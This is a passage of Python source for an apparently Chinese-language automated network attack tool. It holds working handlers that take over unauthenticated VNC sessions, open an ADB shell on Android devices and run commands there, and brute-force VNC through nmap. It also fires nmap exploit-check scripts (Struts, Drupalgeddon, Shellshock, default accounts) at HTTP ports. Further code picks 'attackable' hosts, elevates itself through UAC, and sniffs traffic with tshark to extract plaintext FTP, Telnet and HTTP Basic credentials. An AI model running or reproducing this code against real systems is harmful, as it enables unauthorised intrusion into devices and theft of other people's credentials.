    return False, f"MongoDB 未命中未授权访问：{evidence or err or '无输出'}"


def attack_vnc(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    try:
        with socket.create_connection((ip, port), timeout=4) as sock:
            sock.settimeout(3)
            banner = _recv_exact(sock, 12)
            if not banner.startswith(b"RFB "):
                return False, f"非 VNC 服务或握手失败：{_short(banner, 80)}"
            m = re.match(rb"RFB\s+(\d{3})\.(\d{3})", banner)
            major, minor = (int(m.group(1)), int(m.group(2))) if m else (3, 8)
            if (major, minor) >= (3, 7):
                sock.sendall(b"RFB 003.008\n")
                count_b = _recv_exact(sock, 1)
                if not count_b:
                    return False, "VNC 握手无响应"
                count = count_b[0]
                if count == 0:
                    reason_len = struct.unpack(">I", _recv_exact(sock, 4))[0]
                    reason = _recv_exact(sock, min(reason_len, 512))
                    return False, f"VNC 拒绝握手：{_short(reason, 160)}"
                types = _recv_exact(sock, count)
                if 1 in types:
                    sock.sendall(b"\x01")
                    result = _recv_exact(sock, 4)
                    if result == b"\x00\x00\x00\x00":
                        sock.sendall(b"\x01")  # ClientInit: shared=1
                        init = _recv_exact(sock, 24)
                        if init:
                            return True, "VNC 无认证访问成功（安全类型 None），RFB 会话已建立"
                else:
                    return _nmap_brute(ip, port, "vnc-brute", cfg, timeout=55,
                                       use_userdb=False)
            else:
                sock.sendall(b"RFB 003.003\n")
                sec = struct.unpack(">I", _recv_exact(sock, 4))[0]
                if sec == 1:
                    sock.sendall(b"\x01")
                    init = _recv_exact(sock, 24)
                    return True, ("VNC 无认证访问成功（RFB 3.3，安全类型 None）"
                                  f"，ServerInit 长度 {len(init)}")
                return False, f"VNC 需要认证（security type={sec}）"
    except Exception as exc:
        try:
            ok, detail = _nmap_brute(ip, port, "vnc-brute", cfg, timeout=55, use_userdb=False)
            return ok, f"RFB 握手失败（{_short(str(exc), 100)}）；{detail}"
        except Exception:
            return False, f"VNC 无认证探测失败：{_short(str(exc), 180)}"
    return _nmap_brute(ip, port, "vnc-brute", cfg, timeout=55, use_userdb=False)


def _adb_packet(cmd: int, arg0: int, arg1: int, payload: bytes = b"") -> bytes:
    checksum = sum(payload) & 0xFFFFFFFF
    return struct.pack("<IIIIII", cmd, arg0, arg1, len(payload), checksum,
                       cmd ^ 0xFFFFFFFF) + payload


def _adb_read(sock: socket.socket):
    header = _recv_exact(sock, 24)
    if len(header) < 24:
        return None
    cmd, arg0, arg1, length, _, magic = struct.unpack("<IIIIII", header)
    if magic != (cmd ^ 0xFFFFFFFF) or length > 2_000_000:
        return None
    return cmd, arg0, arg1, _recv_exact(sock, length)


def attack_adb(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    try:
        with socket.create_connection((ip, port), timeout=4) as sock:
            sock.settimeout(4)
            sock.sendall(_adb_packet(ADB_CNXN, 0x01000001, 4096,
                                     b"host::features=shell_v2:\x00"))
            msg = _adb_read(sock)
            if not msg:
                return False, "ADB 无响应或协议不匹配"
            cmd, _, _, _ = msg
            if cmd == ADB_AUTH:
                return False, "ADB 要求 RSA 授权（设备未授权，未命中）"
            if cmd != ADB_CNXN:
                return False, f"ADB 返回非预期命令 0x{cmd:08X}"
            # 调试会话已建立，打开 shell 执行 id 作为证据
            sock.sendall(_adb_packet(ADB_OPEN, 1, 0, b"shell:id\x00"))
            remote, sent, output = 0, False, b""
            deadline = time.monotonic() + 5.0
            while time.monotonic() < deadline:
                try:
                    msg = _adb_read(sock)
                except socket.timeout:
                    break
                if not msg:
                    break
                c, a0, _, payload = msg
                if c == ADB_OKAY:
                    if a0:
                        remote = a0
                    if remote and not sent:
                        sock.sendall(_adb_packet(ADB_WRTE, 1, remote, b"id\n"))
                        sent = True
                elif c == ADB_WRTE:
                    output += payload
                    sock.sendall(_adb_packet(ADB_OKAY, 1, a0 or remote))
                elif c == ADB_CLSE:
                    break
            text = _short(output, 260)
            return True, ("ADB 未授权调试成功，已建立 shell；id 输出："
                          + (text or "空（会话已建立）"))
    except Exception as exc:
        return False, f"ADB 探测失败：{_short(str(exc), 180)}"


def attack_http(ip: str, port: int, cfg: dict) -> tuple[bool, str]:
    tls = port in TLS_PORTS
    try:
        status, _, body = _http_request(ip, port, "/", timeout=3.5, tls=tls)
        title_m = re.search(rb"<title[^>]*>(.*?)</title>", body, re.S | re.I)
        title = _short(title_m.group(1), 80) if title_m else ""
        root = f"GET / → HTTP {status}" + (f" 标题「{title}」" if title else "")
    except Exception as exc:
        root = f"GET / 失败（{_short(str(exc), 100)}）"
    scripts = ("http-vuln-cve2017-5638,http-vuln-cve2014-3704,http-vuln-cve2015-1635,"
               "http-shellshock,http-default-accounts,http-enum,http-title,"
               "http-headers,http-methods")
    out, err = _nmap_run(ip, port, scripts, timeout=50)
    evidence = _nmap_evidence(out, 1100)
    if _nmap_positive(out):
        return True, f"{root}；{evidence or 'nmap HTTP 脚本命中漏洞/默认口令'}"
    detail = f"{root}；未命中已知脚本漏洞/默认口令"
    if evidence:
        detail += f"：{evidence}"
    elif err:
        detail += f"：{err}"
    return False, detail


ATTACK_HANDLERS = {
    21: attack_ftp,
    22: attack_ssh,
    23: attack_telnet,
    80: attack_http,
    443: attack_http,
    445: attack_smb,
    1433: attack_mssql,
    2375: attack_docker,
    3306: attack_mysql,
    3389: attack_rdp,
    5432: attack_pgsql,
    5555: attack_adb,
    5900: attack_vnc,
    5985: attack_winrm,
    6379: attack_redis,
    8000: attack_http,
    8080: attack_http,
    8090: attack_http,
    8443: attack_http,
    8888: attack_http,
    9200: attack_elasticsearch,
    11211: attack_memcached,
    27017: attack_mongodb,
}


def build_attack_targets(summary_rows, ports_map: dict[str, set[int]],
                         all_port_ips: set[str]) -> list[dict]:
    """从扫描汇总里挑出有已知攻击面端口的靶机，并生成编号列表。"""
    candidates = []
    for row in summary_rows:
        ip, brand, dtype, mac = row[0], row[1], row[2], row[4]
        if ip in all_port_ips:
            continue
        ports = sorted(p for p in ports_map.get(ip, set()) if p in ATTACK_PORTS)
        if not ports:
            continue
        candidates.append({
            "ip": ip, "brand": brand, "dtype": dtype, "mac": mac,
            "ports": ports,
            "risk": "高" if any(p in HIGH_RISK_PORTS for p in ports) else "中",
            "surface": [f"{ATTACK_PORTS[p][0]}({ATTACK_PORTS[p][1]})" for p in ports],
        })
    return candidates


def print_attack_candidates(candidates: list[dict]):
    print("\n" + "=" * 92)
    print(f"可攻击靶机（按开放端口/指纹筛选，共 {len(candidates)} 台）")
    if not candidates:
        print("  未发现带已知攻击面端口的靶机（需要开启端口指纹；蜜罐/全端口应答设备已排除）")
        print("=" * 92)
        return
    print(f"  {'编号':<4} {'IP地址':<16} {'风险':<4} {'品牌/设备':<24} {'开放端口':<30} 攻击面")
    for idx, c in enumerate(candidates, 1):
        ports = ",".join(str(p) for p in c["ports"])
        surface = "；".join(c["surface"])
        print(f"  {idx:<6} {c['ip']:<18} {c['risk']:<6} "
              f"{c['brand'] + '/' + c['dtype']:<26} {ports:<32} {_short(surface, 150)}")
    print("=" * 92)


def parse_attack_selection(text: str, count: int) -> list[int]:
    text = str(text or "").strip().lower()
    if not text or text in ("0", "q", "quit", "skip"):
        return []
    if text in ("all", "*", "a", "全部"):
        return list(range(1, count + 1))
    picked: set[int] = set()
    for part in re.split(r"[,，\s]+", text):
        if not part:
            continue
        m = re.fullmatch(r"(\d+)(?:\s*[-~]\s*(\d+))?", part)
        if not m:
            raise ValueError(f"无法识别的编号/范围：{part}")
        start = int(m.group(1))
        end = int(m.group(2) or start)
        if start > end:
            start, end = end, start
        if start < 1 or end > count:
            raise ValueError(f"编号超出范围：1-{count}")
        picked.update(range(start, end + 1))
    return sorted(picked)


def choose_attack_targets(candidates: list[dict], preset=None) -> list[dict]:
    if not candidates:
        return []
    preset_text = str(preset).strip() if preset is not None else None
    if preset_text is not None:
        try:
            indices = parse_attack_selection(preset_text, len(candidates))
        except ValueError as exc:
            print(f"[!] --attack 参数无效：{exc}，跳过自动攻击")
            return []
        return [candidates[i - 1] for i in indices]

    is_tty = bool(getattr(sys.stdin, "isatty", lambda: False)())
    if not is_tty:
        print("[!] 当前非交互终端且未指定 --attack，跳过自动攻击（可用 --attack 1,3-5 或 --attack all）")
        return []
    while True:
        try:
            answer = input("请选择要自动攻击的靶机编号（如 1,3-5；all=全部；0/回车=跳过）: ")
        except (EOFError, KeyboardInterrupt):
            print()
            return []
        try:
            indices = parse_attack_selection(answer, len(candidates))
        except ValueError as exc:
            print(f"[!] {exc}，请重新输入")
            continue
        return [candidates[i - 1] for i in indices]


# ---------------------- 管理员权限提示 / Wireshark 抓包辅助 ----------------------
_TSHARK_FIELDS_CACHE: dict[str, set[str]] = {}


def is_windows_admin() -> bool:
    """当前进程是否具有 Windows 管理员权限。"""
    if not IS_WINDOWS:
        return False
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def _is_interactive_console() -> bool:
    return bool(getattr(sys.stdin, "isatty", lambda: False)())


def _message_box(text: str, title: str, flags: int) -> int:
    """弹出原生 Windows 消息框，返回 MessageBoxW 的按钮结果。"""
    if not IS_WINDOWS:
        return 0
    try:
        return int(ctypes.windll.user32.MessageBoxW(0, text, title, flags))
    except Exception:
        return 0


def _relaunch_as_admin() -> bool:
    """通过 UAC 以管理员身份重新启动当前脚本，并保留原命令行参数。"""
    if not IS_WINDOWS:
        return False
    try:
        exe = sys.executable
        if getattr(sys, "frozen", False):
            params = subprocess.list2cmdline(sys.argv[1:])
        else:
            params = subprocess.list2cmdline([os.path.abspath(__file__)] + sys.argv[1:])
        shell32 = ctypes.windll.shell32
        shell32.ShellExecuteW.argtypes = [
            ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_wchar_p,
            ctypes.c_wchar_p, ctypes.c_wchar_p, ctypes.c_int,
        ]
        shell32.ShellExecuteW.restype = ctypes.c_void_p
        result = shell32.ShellExecuteW(None, "runas", exe, params, os.getcwd(), 1)
        return bool(result) and int(result) > 32
    except Exception as exc:
        print(f"[!] 请求管理员重启失败：{exc}")
        return False


def ensure_admin_for_wireshark(cfg: dict) -> bool:
    """非管理员且启用抓包时弹窗，询问是否以管理员身份重新启动。

    返回 True：继续在当前进程运行。
    返回 False：已请求管理员重启，或用户取消了启动/重启，调用方应退出。
    """
    if not IS_WINDOWS:
        return True
    if not cfg.get("wireshark", True):
        return True
    if not cfg.get("admin_prompt", True):
        return True
    if is_windows_admin():
        return True

    if not _is_interactive_console():
        print("[!] 当前不是管理员，Wireshark 抓包可能失败；非交互模式跳过管理员弹窗。")
        print("    建议使用管理员终端运行脚本，或确认 Npcap 已授予当前用户抓包权限。")
        return True

    # MB_YESNO | MB_ICONWARNING | MB_TOPMOST | MB_SETFOREGROUND
    flags = 0x00000004 | 0x00000030 | 0x00040000 | 0x00010000
    answer = _message_box(
        "Wireshark 抓包需要管理员权限和 Npcap。\n\n"
        "是否以管理员身份重新启动 Auto arp attack？\n\n"
        "选择“是”：弹出 UAC，确认后以管理员权限重新启动脚本。\n"
        "选择“否”：继续以普通权限运行，抓包可能启动失败，扫描仍可进行。",
        f"{TOOL_NAME} — 需要管理员权限", flags)
    if answer == 6:  # IDYES
        if _relaunch_as_admin():
            print("[i] 已请求以管理员身份重新启动，当前进程退出。")
            return False
        _message_box(
            "以管理员身份启动失败或已取消 UAC。\n请手动打开管理员终端后再运行脚本。",
            f"{TOOL_NAME} — 管理员启动失败",
            0x00000000 | 0x00000010 | 0x00040000)
        print("[!] 未获得管理员权限，已退出。请手动使用管理员身份运行。")
        return False
    if answer == 7:  # IDNO
        print("[i] 继续以普通权限运行；Wireshark 抓包可能失败。")
        return True
    print("已取消管理员启动。")
    return False


def find_wireshark_tool(name: str) -> str | None:
    """查找 Wireshark 套件工具：tshark / capinfos / wireshark。"""
    exe = name + (".exe" if IS_WINDOWS else "")
    found = shutil.which(name) or shutil.which(exe)
    if found:
        return found
    dirs = []
    custom = os.environ.get("WIRESHARK_DIR", "").strip()
    if custom:
        dirs.append(custom)
    for env_name in ("ProgramFiles", "ProgramFiles(x86)", "LOCALAPPDATA"):
        base = os.environ.get(env_name)
        if base:
            dirs.append(os.path.join(base, "Wireshark"))
            dirs.append(os.path.join(base, "Programs", "Wireshark"))
    dirs += [r"C:\Program Files\Wireshark", r"C:\Program Files (x86)\Wireshark",
             "/usr/bin", "/usr/local/bin", "/opt/homebrew/bin"]
    for folder in dirs:
        path = os.path.join(folder, exe)
        if os.path.isfile(path):
            return path
    return None


def _run_wire_tool(cmd: list[str], timeout: int = 30) -> tuple[int, str, str]:
    kwargs = {"capture_output": True, "timeout": timeout,
              "encoding": "utf-8", "errors": "replace"}
    if IS_WINDOWS:
        kwargs["creationflags"] = getattr(subprocess, "CREATE_NO_WINDOW", 0)
    try:
        cp = subprocess.run(cmd, **kwargs)
        return cp.returncode, cp.stdout or "", cp.stderr or ""
    except subprocess.TimeoutExpired as exc:
        return -1, _as_text(exc.stdout), f"命令超时（>{timeout}s）"
    except Exception as exc:
        return -1, "", str(exc)


def _tshark_interface_list(tshark: str) -> tuple[list[dict], str]:
    rc, out, err = _run_wire_tool([tshark, "-D"], timeout=15)
    interfaces = []
    for line in out.splitlines():
        m = re.match(r"^\s*(\d+)\.\s+(\S+)(?:\s+\((.*)\))?\s*$", line)
        if not m:
            continue
        interfaces.append({"index": m.group(1), "device": m.group(2),
                           "name": (m.group(3) or m.group(2)).strip()})
    return interfaces, _short(err, 300) if rc != 0 else ""


def _iface_short_name(name: str) -> str:
    """Ethernet adapter 以太网 / 无线局域网适配器 WLAN -> 以太网 / WLAN"""
    s = name.strip()
    m = re.search(r"(?:adapter|适配器)\s+(.+)$", s, re.I)
    return m.group(1).strip() if m else s


def _choose_wireshark_interface(tshark: str, target_ips: list[str],
                                cfg: dict) -> tuple[dict | None, str]:
    interfaces, err = _tshark_interface_list(tshark)
    if not interfaces:
        return None, err or "tshark -D 未返回抓包接口"

    explicit = str(cfg.get("wireshark_interface") or "").strip()
    if explicit:
        key = explicit.casefold()
        for item in interfaces:
            if key in (item["index"].casefold(), item["device"].casefold(),
                       item["name"].casefold()):
                return item, ""
        for item in interfaces:
            if key in item["name"].casefold() or key in item["device"].casefold():
                return item, ""
        names = "、".join(f"{i['index']}:{i['name']}" for i in interfaces[:15])
        return None, f"未找到指定抓包网卡「{explicit}」；可用接口：{names}"

    local = list_local_interfaces(include_virtual=bool(cfg.get("include_virtual")))
    target_objs = []
    for ip in target_ips:
        try:
            target_objs.append(ipaddress.ip_address(ip))
        except ValueError:
            pass
    relevant = [i for i in local if any(ip in i.net for ip in target_objs)] or local
    relevant.sort(key=lambda i: (i.is_virtual, not bool(i.gateway)))
    for iface in relevant:
        alias = _iface_short_name(iface.name)
        keys = {k.casefold() for k in (alias, iface.name, iface.desc) if k}
        for item in interfaces:
            friendly = item["name"].casefold()
            if friendly in keys or (len(alias) > 1 and alias.casefold() in friendly):
                return item, ""

    # 兜底：跳过回环、VPN、蓝牙和 Wi-Fi Direct 虚拟接口
    for item in interfaces:
        low = item["name"].casefold()
        if any(h in low for h in ("loopback", "回环", "radmin", "vpn", "tailscale",
                                  "zerotier", "bluetooth", "蓝牙")):
            continue
        if low.startswith("本地连接*") or "wi-fi direct" in low:
            continue
        return item, ""
    return None, "未识别到可用的物理抓包网卡"


def _tshark_field_names(tshark: str) -> set[str]:
    if tshark in _TSHARK_FIELDS_CACHE:
        return _TSHARK_FIELDS_CACHE[tshark]
    rc, out, _ = _run_wire_tool([tshark, "-G", "fields"], timeout=45)
    fields: set[str] = set()
    if rc == 0:
        for line in out.splitlines():
            if line.startswith("F\t"):
                parts = line.split("\t")
                if len(parts) >= 3:
                    fields.add(parts[2].strip())
    _TSHARK_FIELDS_CACHE[tshark] = fields
    return fields


def _tshark_field_rows(tshark: str, pcap: str, fields: list[str], display_filter: str = "",
                       limit: int = 300, timeout: int = 35) -> tuple[list[dict], str]:
    cmd = [tshark, "-r", pcap, "-n", "-T", "fields", "-E", "quote=n",
           "-E", "occurrence=f", "-c", str(limit)]
    for field in fields:
        cmd += ["-e", field]
    if display_filter:
        cmd += ["-Y", display_filter]
    rc, out, err = _run_wire_tool(cmd, timeout=timeout)
    rows: list[dict] = []
    if rc != 0:
        return rows, _short(err or out, 300)
    for line in out.splitlines():
        parts = line.split("\t", len(fields) - 1)
        if len(parts) == len(fields):
            rows.append(dict(zip(fields, parts)))
    return rows, ""


def _format_packet_row(row: dict) -> str:
    src = row.get("ip.src", "") or row.get("arp.src.proto_ipv4", "") or "?"
    dst = row.get("ip.dst", "") or row.get("arp.dst.proto_ipv4", "") or "?"
    sport, dport = row.get("tcp.srcport", ""), row.get("tcp.dstport", "")
    if sport or dport:
        endpoint = f"{src}:{sport or '*'} → {dst}:{dport or '*'}"
    else:
        endpoint = f"{src} → {dst}"
    frame = row.get("frame.number", "?")
    rel = row.get("frame.time_relative", "")
    proto = row.get("_ws.col.Protocol", "")
    info = row.get("_ws.col.Info", "")
    return _short(f"#{frame} +{rel}s {endpoint} [{proto}] {info}", 320)


def _format_evidence_row(row: dict) -> str:
    bits: list[str] = []
    auth = (row.get("http.authbasic") or "").strip()
    if auth:
        decoded = ""
        try:
            decoded = base64.b64decode(auth).decode("utf-8", "replace")
            if not all(32 <= ord(ch) < 127 for ch in decoded):
                decoded = ""
        except Exception:
            decoded = ""
        bits.append("HTTP Basic 凭据：" + _short(auth, 160)
                    + (f"（解码：{_short(decoded, 120)}）" if decoded else ""))
    authz = (row.get("http.authorization") or "").strip()
    if authz and not auth:
        bits.append("HTTP Authorization：" + _short(authz, 180))
    cmd = (row.get("ftp.request.command") or "").strip()
    arg = (row.get("ftp.request.arg") or "").strip()
    if cmd:
        bits.append(f"FTP {cmd} {arg}".strip())
    tel = (row.get("telnet.data") or "").strip()
    if tel:
        bits.append("Telnet 明文：" + _short(tel, 220))
    if not bits:
        info = (row.get("_ws.col.Info") or "").strip()
        if info:
            bits.append(_short(info, 240))
    frame = row.get("frame.number", "?")
    src, dst = row.get("ip.src", "?"), row.get("ip.dst", "?")
    proto = row.get("_ws.col.Protocol", "")
    return _short(f"帧 {frame} {src} → {dst} [{proto}] " + "；".join(bits), 420)


def _capinfos_summary(capinfos: str | None, pcap: str) -> tuple[str, str, str]:
    if not capinfos:
        return "", "", ""
    rc, out, _ = _run_wire_tool([capinfos, "-c", "-u", "-s", pcap], timeout=25)
    if not out:
        return "", "", ""
    packets = re.search(r"Number of packets:\s*([^\r\n]+)", out)
    duration = re.search(r"Capture duration:\s*([^\r\n]+)", out)
    size = re.search(r"File size:\s*([^\r\n]+)", out)
    return (_short(packets.group(1), 40) if packets else "",
            _short(duration.group(1), 80) if duration else "",
            _short(size.group(1), 80) if size else "")


def _capture_stderr_reader(proc, sink: list[str], ready: threading.Event):
    """读取 tshark 的 stderr，看到 Capturing on 即表示网卡抓包会话已就绪。"""
    try:
        for raw in iter(proc.stderr.readline, b""):
            line = _as_text(raw).strip()
            if line:
                sink.append(line)
            if "capturing on" in line.lower():
                ready.set()
    except Exception:
        pass
    finally:
        ready.set()


class WiresharkCapture:
    """攻击期间在目标所在网卡上抓包，结束后用 tshark/capinfos 生成辅助分析。"""

    def __init__(self, cfg: dict, base_output: str, target_ips: list[str]):
        self.cfg = cfg
        self.base_output = base_output
        self.targets = sorted({ip for ip in target_ips if ip}, key=ip_key)
        self.tshark = find_wireshark_tool("tshark")
        self.capinfos = find_wireshark_tool("capinfos")
        self.wireshark = find_wireshark_tool("wireshark")
        self.interface: dict | None = None
        self.filter = ""
        self.pcap = ""
        self.proc: subprocess.Popen | None = None
        self._reader: threading.Thread | None = None
        self._stderr_lines: list[str] = []
        self._ready = threading.Event()
        self.started = False
        self.error = ""

    def start(self) -> bool:
        if not self.tshark:
            self.error = "未找到 tshark（检查 Wireshark 安装或 PATH）"
            return False
        if not self.targets:
            self.error = "没有目标 IP"
            return False
        interface, err = _choose_wireshark_interface(self.tshark, self.targets, self.cfg)
        if not interface:
            self.error = err
            return False
        self.interface = interface
        self.filter = " or ".join(f"host {ip}" for ip in self.targets)

        base_dir = ""
        if self.base_output:
            base_dir = os.path.dirname(os.path.abspath(self.base_output))
        if not base_dir:
            base_dir = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
        try:
            os.makedirs(base_dir, exist_ok=True)
        except OSError as exc:
            self.error = f"抓包目录不可用：{exc}"
            return False
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        pcap = os.path.join(base_dir, f"内网_Wireshark抓包_{stamp}.pcapng")
        suffix = 2
        while os.path.exists(pcap):
            pcap = os.path.join(base_dir, f"内网_Wireshark抓包_{stamp}_{suffix}.pcapng")
            suffix += 1
        self.pcap = pcap

        cmd = [self.tshark, "-i", interface["device"], "-f", self.filter,
               "-w", pcap, "-q", "-n"]
        max_mb = int(self.cfg.get("wireshark_max_mb") or 0)
        if max_mb > 0:
            cmd += ["-a", f"filesize:{max_mb * 1024}"]
        kwargs = {"stdout": subprocess.DEVNULL, "stderr": subprocess.PIPE,
                  "stdin": subprocess.DEVNULL}
        if IS_WINDOWS:
            # 独立进程组才能用 CTRL_BREAK_EVENT 让 tshark 正常写完 pcapng 尾部
            kwargs["creationflags"] = getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0)
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= getattr(subprocess, "STARTF_USESHOWWINDOW", 0)
            startupinfo.wShowWindow = getattr(subprocess, "SW_HIDE", 0)
            kwargs["startupinfo"] = startupinfo
        try:
            self.proc = subprocess.Popen(cmd, **kwargs)
        except Exception as exc:
            self.error = f"tshark 启动失败：{exc}"
            return False

        self._stderr_lines = []
        self._ready = threading.Event()
        self._reader = threading.Thread(
            target=_capture_stderr_reader,
            args=(self.proc, self._stderr_lines, self._ready), daemon=True)
        self._reader.start()
        # 等 "Capturing on ..." 出现，避免攻击请求早于抓包会话就绪而漏包
        self._ready.wait(timeout=6.0)
        if self.proc.poll() is not None:
            if self._reader:
                self._reader.join(timeout=1.5)
            text = _short(" ".join(self._stderr_lines), 400)
            self.error = f"tshark 提前退出：{text or '无错误输出'}"
            self.proc = None
            return False
        if not self._ready.is_set():
            self.stop()
            self.error = "等待 tshark 抓包会话就绪超时（检查抓包权限/Npcap）"
            return False
        # "Capturing on" 之后 Npcap 还需一小段时间才真正开始收包，等它就绪再放行攻击
        time.sleep(0.5)
        if self.proc.poll() is not None:
            if self._reader:
                self._reader.join(timeout=1.5)
            text = _short(" ".join(self._stderr_lines), 400)
            self.error = f"tshark 抓包中途退出：{text or '无错误输出'}"
            self.proc = None
            return False
        self.started = True
        print(f"[Wireshark] 已开始抓包：网卡「{interface['name']}」，过滤器 {self.filter}")
        print(f"[Wireshark] 抓包文件：{pcap}")
        return True

    def stop(self):
        proc, self.proc = self.proc, None
        self.started = False
        if not proc:
            return
        if proc.poll() is None:
            # 给 tshark 一点时间收完内核缓冲里的最后一批报文，再让它写完 pcapng
            time.sleep(0.8)
            try:
                if IS_WINDOWS:
                    proc.send_signal(signal.CTRL_BREAK_EVENT)
                else:
                    proc.send_signal(signal.SIGINT)
            except Exception:
                try:
                    proc.terminate()
                except Exception:
                    pass
        try:
            proc.wait(timeout=6)
        except subprocess.TimeoutExpired:
            proc.kill()
            try:
                proc.wait(timeout=3)
            except Exception:
                pass
        except Exception:
            pass
        if self._reader:
            self._reader.join(timeout=1.5)

    def analyze(self) -> dict:
        info = {
            "ok": False, "pcap": self.pcap, "filter": self.filter,
            "interface": self.interface["name"] if self.interface else "",
            "tshark": self.tshark, "wireshark": self.wireshark,
            "error": "", "packet_count": "", "duration": "", "file_size": "",
            "summary": "", "protocol_stats": [], "conversations": [],
            "evidence": [], "packets": [],
        }
        if not self.pcap or not os.path.isfile(self.pcap):
            info["error"] = self.error or "抓包文件未生成"
            return info
        info["ok"] = True
        info["packet_count"], info["duration"], info["file_size"] = _capinfos_summary(
            self.capinfos, self.pcap)
        if not self.tshark:
            info["error"] = "tshark 不存在，跳过报文分析"
            return info

        parts = []
        if info["packet_count"]:
            parts.append(f"{info['packet_count']} 个报文")
        if info["duration"]:
            parts.append(f"时长 {info['duration']}")
        if info["file_size"]:
            parts.append(f"文件 {info['file_size']}")
        info["summary"] = "，".join(parts) or "已生成抓包文件"

        rc, out, _ = _run_wire_tool(
            [self.tshark, "-r", self.pcap, "-n", "-q", "-z", "io,phs"], timeout=35)
        if rc == 0:
            stats = []
            for line in out.splitlines():
                if "frames:" in line and "bytes:" in line:
                    stats.append(_short(line.strip(), 200))
                    if len(stats) >= 18:
                        break
            info["protocol_stats"] = stats

        rc, out, _ = _run_wire_tool(
            [self.tshark, "-r", self.pcap, "-n", "-q", "-z", "conv,tcp"], timeout=35)
        if rc == 0:
            convs = []
            for line in out.splitlines():
                if "<->" in line:
                    convs.append(_short(line.strip(), 240))
                    if len(convs) >= 12:
                        break
            info["conversations"] = convs

        base_fields = ["frame.number", "frame.time_relative", "ip.src", "tcp.srcport",
                       "ip.dst", "tcp.dstport", "_ws.col.Protocol", "_ws.col.Info"]
        summary_rows, summary_err = _tshark_field_rows(
            self.tshark, self.pcap, base_fields, limit=300)
        if summary_err:
            info["error"] = summary_err
        else:
            info["packets"] = summary_rows

        available = _tshark_field_names(self.tshark)
        optional = [f for f in ("http.authbasic", "http.authorization",
                                "ftp.request.command", "ftp.request.arg", "telnet.data")
                    if f in available]
        display_exprs = []
        if "ftp.request.command" in available:
            display_exprs.append('ftp.request.command == "USER" || ftp.request.command == "PASS"')
        if "http.authbasic" in available:
            display_exprs.append("http.authbasic")
        elif "http.authorization" in available:
            display_exprs.append("http.authorization")
        if "telnet.data" in available:
            display_exprs.append("telnet.data")
        if optional and display_exprs:
            evidence_fields = base_fields + optional
            ev_rows, ev_err = _tshark_field_rows(
                self.tshark, self.pcap, evidence_fields,
                display_filter=" || ".join(display_exprs), limit=100)
            if ev_err and not info["error"]:
                info["error"] = ev_err
            else:
                for row in ev_rows:
                    text = _format_evidence_row(row)
                    if text and text not in info["evidence"]:
                        info["evidence"].append(text)
        return info


def print_wireshark_summary(info: dict | None):
    if not info:
        return
    if not info.get("ok"):
        print(f"\n[Wireshark] 抓包未完成：{info.get('error') or '原因未知'}")
        return
    print("\n" + "-" * 92)
    print(f"[Wireshark] 抓包完成：{info.get('pcap')}")
    print(f"  网卡：{info.get('interface') or '-'}；过滤器：{info.get('filter') or '-'}；"
          f"{info.get('summary') or ''}")
    evidence = info.get("evidence") or []
    if evidence:
        print(f"  tshark 从报文中提取到 {len(evidence)} 条凭据/明文线索：")
        for line in evidence[:8]:
            print("   ", line)
    else:
        print("  tshark 未提取到明文凭据；协议统计和报文样本已写入攻击报告。")
    if info.get("error"):
        print(f"  分析提示：{info['error']}")
    print("-" * 92)


def open_wireshark_gui(info: dict | None, cfg: dict):
    """攻击完成后用 Wireshark 图形界面打开抓包文件。"""
    if not info or not info.get("ok"):
        return None
    pref = cfg.get("wireshark_gui")
    if pref is None:
        pref = bool(getattr(sys.stdin, "isatty", lambda: False)())
    if not bool(pref):
        return None
    exe = info.get("wireshark") or find_wireshark_tool("wireshark")
    pcap = info.get("pcap")
    if not exe or not pcap or not os.path.isfile(pcap):
        print("[!] 未找到 Wireshark 图形程序或抓包文件，图形界面打开步骤已跳过")
        return None
    try:
        subprocess.Popen([exe, pcap], stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL)
    except Exception as exc:
        print(f"[!] 启动 Wireshark 图形界面失败：{exc}")
        return None
    print(f"[Wireshark] 已用 Wireshark 图形界面打开抓包文件：{pcap}")
    return exe


def _wireshark_report_lines(info: dict | None) -> list[str]:
    if not info:
        return []
    lines = ["【Wireshark 抓包辅助分析】"]
    if not info.get("ok"):
        lines.append("抓包未完成：" + str(info.get("error") or "原因未知"))
        lines.append("")
        return lines
    lines.append(f"抓包文件：{info.get('pcap', '')}")
    lines.append(f"抓包网卡：{info.get('interface', '')}；BPF 过滤器：{info.get('filter', '')}")
    lines.append(f"报文统计：{info.get('summary', '')}")
    stats = info.get("protocol_stats") or []
    if stats:
        lines.append("协议层级统计（tshark -z io,phs）：")
        lines += ["  " + s for s in stats]
    convs = info.get("conversations") or []
    if convs:
        lines.append("TCP 会话（前 12 条）：")
        lines += ["  " + s for s in convs]
    evidence = info.get("evidence") or []
    lines.append(f"Wireshark 提取的凭据/明文线索（{len(evidence)} 条）：")
    if evidence:
        lines += ["  " + s for s in evidence[:30]]
    else:
        lines.append("  未提取到")
    packets = info.get("packets") or []
    sample = packets[:30]
    lines.append(f"报文样本（前 {len(sample)} 条，共解析 {len(packets)} 条）：")
    if sample:
        lines += ["  " + _format_packet_row(row) for row in sample]
    else:
        lines.append("  没有解析到报文")
    if info.get("error"):
        lines.append("分析提示：" + str(info["error"]))
    lines.append("")
    return lines


def auto_attack(targets: list[dict], cfg: dict, base_output: str = "") -> list[dict]:
    results: list[dict] = []
    total_steps = sum(len(t["ports"]) for t in targets)
    step = 0
    cfg.pop("_wireshark", None)
    capture = None
    if cfg.get("wireshark", True):
        capture = WiresharkCapture(cfg, base_output, [t["ip"] for t in targets])
        if not capture.start():
            cfg["_wireshark"] = capture.analyze()
            print_wireshark_summary(cfg["_wireshark"])
            capture = None

    print("\n" + "=" * 92)
    print(f"开始自动攻击：{len(targets)} 台靶机 / {total_steps} 个服务端口")
    if capture:
        print("Wireshark/tshark 正在后台抓包，攻击结束后生成报文分析报告。")
    print("=" * 92)
    try:
        for target in targets:
            ip = target["ip"]
            print(f"\n[目标 {ip}] {target['brand']}/{target['dtype']}  MAC={target['mac']}  "
                  f"攻击面={'；'.join(target['surface'])}")
            for port in target["ports"]:
                step += 1
                service, action = ATTACK_PORTS[port]
